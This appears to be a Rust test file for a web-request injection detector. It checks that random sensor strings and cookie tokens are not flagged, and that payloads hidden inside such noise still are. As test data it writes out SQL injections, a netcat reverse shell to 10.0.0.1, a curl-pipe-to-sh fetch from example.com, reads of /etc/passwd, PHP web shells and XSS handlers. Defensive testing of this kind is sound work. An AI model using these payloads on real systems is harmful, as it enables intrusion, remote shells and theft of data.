//! Random text (bot-manager sensor strings, random tokens in cookies, binary bodies read
//! as text) is not SQL injection, and SQL or shell injection inside random text still is.
//! Every value here is made up: a header of numbers and a base64 run, then printable
//! noise, in places full of `"`.

use crate::indicators::AttackClass::{
    CodeInjection, CommandInjection, CrossSiteScripting, PhpInjection, SqlInjection,
};
use crate::inspect::Inspector;

/// A fixed-seed generator: every run scores the same values.
struct Rng(u64);

impl Rng {
    fn below(&mut self, n: usize) -> usize {
        self.0 ^= self.0 << 13;
        self.0 ^= self.0 >> 7;
        self.0 ^= self.0 << 17;
        (self.0 % n as u64) as usize
    }

    /// `len` printable characters; with `quote`, every fourth or so a `"`; without
    /// quotes of the kind `skip` (the noise before an injection that is the first quote
    /// of its kind)
    fn noise(&mut self, len: usize, quoted: bool, skip: Option<char>) -> String {
        let mut s = String::new();
        while s.len() < len {
            let c = if quoted && self.below(4) == 0 {
                '"'
            } else {
                (b' ' + self.below(95) as u8) as char
            };
            if Some(c) != skip {
                s.push(c);
            }
        }
        s
    }

    fn base64(&mut self, n: usize) -> String {
        const B64: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        (0..n).map(|_| B64[self.below(64)] as char).collect()
    }

    /// A sensor string: numbers separated by `;` and `,`, a base64 run, then noise.
    fn sensor(&mut self, quoted: bool, skip: Option<char>) -> String {
        let head = format!(
            "3;0;1;0;{};{}=;{},{},0,0,{},{};",
            4_000_000 + self.below(999_999),
            self.base64(43),
            self.below(200),
            self.below(200),
            self.below(40),
            self.below(1200)
        );
        let len = 800 + self.below(2500);
        head + &self.noise(len, quoted, skip)
    }
}

fn sql_score(w: &Inspector, loc: &str, v: &str) -> f64 {
    w.inspect_value(loc, v, false)
        .filter(|f| f.class == SqlInjection)
        .map_or(0.0, |f| f.score)
}

/// Sensor strings of both kinds and random cookie tokens: their quotes are followed by
/// comments, operators and brackets by chance, never by SQL.
#[test]
fn random_text_is_no_sql_injection() {
    let w = Inspector::new();
    let mut r = Rng(0x9E37_79B9_7F4A_7C15);
    let mut blocked = Vec::new();
    for i in 0..600 {
        let (loc, v) = match i % 3 {
            0 => ("json.sensor_data", r.sensor(false, None)),
            1 => ("json.sensor_data", r.sensor(true, None)),
            _ => {
                let len = 300 + r.below(1500);
                ("cookie:token", r.noise(len, false, None))
            }
        };
        let s = sql_score(&w, loc, &v);
        if s >= 7.0 {
            blocked.push(format!("{s} {:?}", w.inspect_value(loc, &v, false)));
        }
    }
    // Now and then random text spells what SQL does: the string before a first quote
    // holds four kinds of symbol or fewer, as a login does (`x{'#`, as `admin'#`; a
    // sensor header of `;`, `=`, `,` and one character of noise before a `"`), an
    // operator, a word and a comment follow a first quote (`"*abc#`, as `'|email--`), or
    // `"or"x<` stands as `' or x=`. 10 of these 600 (56 when every quote counted; 9 when
    // a value had to be shorter than 32 characters with three kinds of symbol, which let
    // a bypass after a long login through; 11 while `"or<`, with nothing to compare,
    // counted as `' or x=`).
    assert!(
        blocked.len() <= 10,
        "{} blocked: {blocked:#?}",
        blocked.len()
    );
}

/// Injections inside random text: before it, after it, or in the middle, where the
/// injection's quote is the first of its kind (the one that closes the query's string).
/// Injections that carry SQL's words also block after quotes of the same kind.
#[test]
fn injections_in_random_text_still_block() {
    let w = Inspector::new();
    let mut r = Rng(0xD1B5_4A32_D192_ED03);
    let first_quote = [
        "' or 1=1--",
        "'/**/or/**/1=1--",
        "\"||1=1--",
        "';exec xp_cmdshell 'dir'--",
        "' union select null,version()--",
        "' and sleep(5)#",
        "'|email-- ",
        "x' or name like '%",
    ];
    let words = [
        "' or 1=1--",
        "'/**/or/**/1=1--",
        "';exec xp_cmdshell 'dir'--",
        "' union select null,version()--",
        "\" or \"a\"=\"a",
        "' or ''='",
        "'or''='",
        "x' or x like '%",
    ];
    for quoted in [false, true] {
        for p in first_quote {
            let q = p.chars().find(|c| matches!(c, '\'' | '"'));
            for v in [
                format!("{p}{}", r.noise(600, quoted, None)),
                format!("{}{p}", r.sensor(quoted, q)),
                format!("{}{p}{}", r.sensor(quoted, q), r.noise(600, quoted, None)),
            ] {
                let s = sql_score(&w, "json.sensor_data", &v);
                assert!(s >= 7.0, "{p} ({quoted}): {s} {v:?}");
            }
        }
        for p in words {
            let v = format!(
                "{}{p}{}",
                r.sensor(quoted, None),
                r.noise(600, quoted, None)
            );
            let s = sql_score(&w, "json.sensor_data", &v);
            assert!(s >= 7.0, "{p} ({quoted}): {s} {v:?}");
        }
    }
    // a comment after a value ends the query, whatever follows it: a name, a long
    // address, one with four kinds of symbol
    for p in [
        "admin'-- ",
        "admin'#",
        "admin\")#",
        "user@example.com'-- ",
        "firstname.lastname@companyname.com'-- ",
        "first.last-name+tag@example.com'#",
    ] {
        let v = format!("{p}{}", r.noise(1500, false, None));
        assert!(sql_score(&w, "cookie:user", &v) >= 7.0, "{v:?}");
    }
    // command substitution inside random text
    let v = format!(
        "{}$(id){}",
        r.sensor(false, None),
        r.noise(600, false, None)
    );
    let f = w.inspect_value("json.sensor_data", &v, false);
    assert!(
        f.as_ref()
            .is_some_and(|f| f.class == CommandInjection && f.score >= 7.0),
        "{f:?}"
    );
}

/// Random text spells `$(ar)`, `;w>j|`, `` `rm ?l2…` ``, `<?=` and a backtick, `@{[` and
/// `<x/onabc=` by chance, never a command an injection runs, PHP's or Perl's words or an
/// event handler a browser runs.
#[test]
fn random_text_is_no_code_injection() {
    let w = Inspector::new();
    let mut r = Rng(0x6A09_E667_F3BC_C908);
    let mut blocked = Vec::new();
    for i in 0..1200 {
        let (loc, v) = match i % 3 {
            0 => ("json.sensor_data", r.sensor(false, None)),
            1 => ("json.sensor_data", r.sensor(true, None)),
            _ => {
                let len = 300 + r.below(1500);
                ("body", r.noise(len, false, None))
            }
        };
        let code = [
            CommandInjection,
            PhpInjection,
            CodeInjection,
            CrossSiteScripting,
        ];
        let f = w.inspect_value(loc, &v, false);
        if let Some(f) = f.filter(|f| f.score >= 7.0 && code.contains(&f.class)) {
            blocked.push(format!("{f:?}"));
        }
    }
    // none of these 1200; now and then random text spells a probe glued to a word in
    // backticks (`` x`ls` ``) or a short command with a command line's arguments
    // (`;cmd /q /x;`), as an injection does
    assert!(
        blocked.len() <= 1,
        "{} blocked: {blocked:#?}",
        blocked.len()
    );
}

/// Command, PHP, Perl and script injections before random text, after it and inside it:
/// a payload padded with noise keeps its words, so it scores there what it scores alone
/// (`` `id` `` alone is Markdown's inline code, logged and not blocked; glued to a word,
/// as a shell reads a substitution, it blocks).
#[test]
fn code_injections_in_random_text_still_block() {
    let w = Inspector::new();
    let mut r = Rng(0x2545_F491_4F6C_DD1D);
    let mut missed = Vec::new();
    let score = |loc: &str, v: &str| w.inspect_value(loc, v, false).map_or(0.0, |f| f.score);
    for p in [
        ";cat /etc/passwd",
        "$(id)",
        "`id`",
        "x`id`",
        "|nc -e /bin/sh 10.0.0.1 4444",
        "<?php system($_GET['c']); ?>",
        "<?=`$_GET[0]`?>",
        "<?=$_GET[0]($_GET[1])?>",
        "@{[system \"id\"]}",
        "<img src=x onerror=alert(1)>",
        "<svg onload=confirm(1)>",
        "<div onpointerrawupdate=alert(1)>",
        "<p popover id=x onbeforetoggle=alert(1)>",
        // the same dressed otherwise: a dangerous command with arguments, a command line
        // in a substitution, a probe, PHP without a superglobal or behind `@`, Perl
        // through `qx` or a code reference, a handler breaking out of an attribute
        ";rm -rf /tmp/x;",
        "|curl -s http://example.com/a.sh|sh;",
        "$(cat /etc/passwd)",
        ";whoami;",
        "&&ping -c 9 127.0.0.1&&",
        "<?=`id`?>",
        "<?php @eval(base64_decode('aWQ='));?>",
        "<?php echo file_get_contents('/etc/passwd');?>",
        "@{[ qx{id} ]}",
        "@{[ &{\"sys\".\"tem\"}(\"id\") ]}",
        "\" autofocus onfocus=alert(1) x=\"",
    ] {
        let need = score("cookie:token", p).min(7.0);
        assert!(need >= 7.0 || p == "`id`", "{p}: {need}");
        for quoted in [false, true] {
            for v in [
                format!("{p}{}", r.noise(600, quoted, None)),
                format!("{}{p}", r.sensor(quoted, None)),
                format!(
                    "{}{p}{}",
                    r.sensor(quoted, None),
                    r.noise(600, quoted, None)
                ),
            ] {
                for loc in ["json.sensor_data", "cookie:token", "body"] {
                    if score(loc, &v) < need {
                        let f = w.inspect_value(loc, &v, false);
                        missed.push(format!("{p} ({quoted}, {loc}): {f:?}"));
                    }
                }
            }
        }
    }
    assert!(missed.is_empty(), "{} missed: {missed:#?}", missed.len());
}
